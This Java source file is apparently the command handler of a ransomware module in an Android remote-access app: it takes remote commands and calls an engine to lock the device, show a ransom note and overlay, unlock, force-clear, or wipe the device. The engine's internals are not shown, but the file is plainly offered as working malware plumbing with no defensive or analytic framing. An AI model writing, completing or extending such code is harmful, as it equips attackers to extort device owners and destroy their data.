package com.fason.app.commands;

import com.fason.app.core.network.Command;
import com.fason.app.core.network.Envelope;
import com.fason.app.core.network.Link;
import com.fason.app.core.network.Replies;
import com.fason.app.engine.Engines;
import com.fason.app.engine.ransome.RansomeEngine;

import org.json.JSONObject;

public final class RansomeCommand implements Command {
    @Override
    public String type() {
        return "ransome";
    }

    @Override
    public void handle(Envelope req, Link link) throws Exception {
        RansomeEngine engine = Engines.get() != null ? Engines.get().ransome() : null;
        if (engine == null) {
            Replies.notReady(link, req, "Ransome engine");
            return;
        }
        switch (req.action) {
            case "status" -> status(req, link, engine);
            case "lock" -> lock(req, link, engine);
            case "unlock" -> unlock(req, link, engine);
            case "forceClear" -> forceClear(req, link, engine);
            case "wipeDevice" -> wipeDevice(req, link, engine);
            case "note" -> note(req, link, engine);
            case "refreshOverlay" -> refreshOverlay(req, link, engine);
            default -> Replies.bad(link, req, "Unknown action: " + req.action);
        }
    }

    private void status(Envelope req, Link link, RansomeEngine engine) throws Exception {
        Replies.ok(link, req, engine.status());
    }

    private void lock(Envelope req, Link link, RansomeEngine engine) throws Exception {
        JSONObject params = req.data;
        engine.lock(
                params,
                (ok, message, data) -> {
                    if (ok) {
                        try {
                            Replies.ok(link, req, data != null ? data : new JSONObject());
                        } catch (Exception ignored) {
                        }
                    } else {
                        Replies.fail(link, req, "LOCK_FAILED", message);
                    }
                });
    }

    private void unlock(Envelope req, Link link, RansomeEngine engine) throws Exception {
        JSONObject params = req.data;
        engine.unlock(
                params,
                (ok, message, data) -> {
                    if (ok) {
                        try {
                            Replies.ok(link, req, data != null ? data : new JSONObject());
                        } catch (Exception ignored) {
                        }
                    } else {
                        Replies.fail(link, req, "UNLOCK_FAILED", message);
                    }
                });
    }

    private void forceClear(Envelope req, Link link, RansomeEngine engine) throws Exception {
        engine.forceClear(
                (ok, message, data) -> {
                    if (ok) {
                        try {
                            Replies.ok(link, req, data != null ? data : new JSONObject());
                        } catch (Exception ignored) {
                        }
                    } else {
                        Replies.fail(link, req, "FORCE_CLEAR_FAILED", message);
                    }
                });
    }

    private void wipeDevice(Envelope req, Link link, RansomeEngine engine) throws Exception {
        engine.wipeDevice(
                (ok, message, data) -> {
                    if (ok) {
                        try {
                            Replies.ok(link, req, data != null ? data : new JSONObject());
                        } catch (Exception ignored) {
                        }
                    } else {
                        Replies.fail(link, req, "WIPE_FAILED", message);
                    }
                });
    }

    private void note(Envelope req, Link link, RansomeEngine engine) throws Exception {
        String text = req.data.optString("text", "");
        engine.setNote(
                text,
                (ok, message, data) -> {
                    if (ok) {
                        try {
                            Replies.ok(link, req, data != null ? data : new JSONObject());
                        } catch (Exception ignored) {
                        }
                    } else {
                        Replies.fail(link, req, "NOTE_FAILED", message);
                    }
                });
    }

    private void refreshOverlay(Envelope req, Link link, RansomeEngine engine) throws Exception {
        engine.refreshOverlay(
                (ok, message, data) -> {
                    if (ok) {
                        try {
                            Replies.ok(link, req, data != null ? data : new JSONObject());
                        } catch (Exception ignored) {
                        }
                    } else {
                        Replies.fail(link, req, "OVERLAY_FAILED", message);
                    }
                });
    }
}
